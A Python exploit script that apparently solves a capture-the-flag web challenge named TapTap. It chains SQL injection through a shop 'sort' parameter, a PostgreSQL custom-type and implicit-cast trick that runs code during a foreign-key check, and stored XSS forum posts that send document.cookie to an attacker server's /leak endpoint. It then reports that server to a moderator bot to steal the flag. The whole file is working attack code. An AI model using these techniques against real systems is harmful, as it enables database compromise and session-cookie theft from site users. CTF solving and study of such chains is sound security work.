#!/usr/bin/env python3
"""Stage the TapTap SQL/FK exploit and report the attacker page."""
import argparse
import os
import random
import string
from urllib.parse import urljoin
import requests


def sql_literal(value: str) -> str:
    return "'" + value.replace("'", "''") + "'"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--base', required=True, help='public challenge URL')
    ap.add_argument('--attacker', required=True, help='bot-accessible exploit server URL')
    ap.add_argument('--app-origin', default='http://app.test:3000', help='moderator review origin')
    ap.add_argument('--access-token', default=os.getenv('CTFD_ACCESS_TOKEN'), help='instance CTFd access token')
    args = ap.parse_args()

    base = args.base.rstrip('/') + '/'
    attacker = args.attacker.rstrip('/')
    app_origin = args.app_origin.rstrip('/')
    username = 'tap' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))

    s = requests.Session()
    if args.access_token:
        r = s.post(
            urljoin(base, '__ctfd_auth'),
            data={'access_token': args.access_token, 'next': '/'},
            timeout=15,
        )
        r.raise_for_status()
        if 'CTFd Access Token' in r.text:
            raise SystemExit('instance access-token authentication failed')

    r = s.post(urljoin(base, 'register'), data={'username': username, 'password': 'password123'}, timeout=15)
    r.raise_for_status()

    stage = (
        '<iframe sandbox="allow-same-origin" src="/forum/4"></iframe>'
        f'<iframe src="{attacker}/wsframe"></iframe>'
    )
    xss = (
        "<script>location="
        + repr(attacker + '/leak?c=')
        + "+encodeURIComponent(document.cookie)</script>"
    )

    injection = f"""id;
CREATE TYPE player.stage_t AS ENUM ('1','2');
CREATE FUNCTION player.stage_cast(player.stage_t) RETURNS integer LANGUAGE plpgsql AS $$
BEGIN
  IF $1::text = '1' THEN
    INSERT INTO game.forum_posts(title,content,author_name) VALUES
      ('stage',{sql_literal(stage)},'pwn'),
      ('xss',{sql_literal(xss)},'pwn');
  ELSE
    UPDATE game.forum_posts SET content='<iframe></iframe>' WHERE id=3;
  END IF;
  RETURN 1;
END $$;
CREATE CAST (player.stage_t AS integer)
  WITH FUNCTION player.stage_cast(player.stage_t) AS IMPLICIT;
CREATE TABLE player.stage(a player.stage_t REFERENCES game.powerups(id));
INSERT INTO player.stage VALUES ('1');--"""

    r = s.get(urljoin(base, 'shop'), params={'sort': injection}, timeout=20)
    r.raise_for_status()
    check = s.get(urljoin(base, 'forum/3'), timeout=15)
    check.raise_for_status()
    if '/forum/4' not in check.text or '/wsframe' not in check.text:
        raise SystemExit('staging failed: expected post #3 was not created')

    exploit_url = attacker + '/exploit'
    r = s.post(urljoin(base, 'report'), data={'url': exploit_url}, allow_redirects=False, timeout=15)
    if r.status_code not in (302, 303):
        raise SystemExit(f'report failed: HTTP {r.status_code}: {r.text[:200]}')
    print(f'[+] registered as {username}')
    print('[+] SQL/FK privilege escalation staged posts #3 and #4')
    print(f'[+] reported {exploit_url}')
    print('[*] watch exploit_server.py for /leak?c=flag%3D...')


if __name__ == '__main__':
    main()
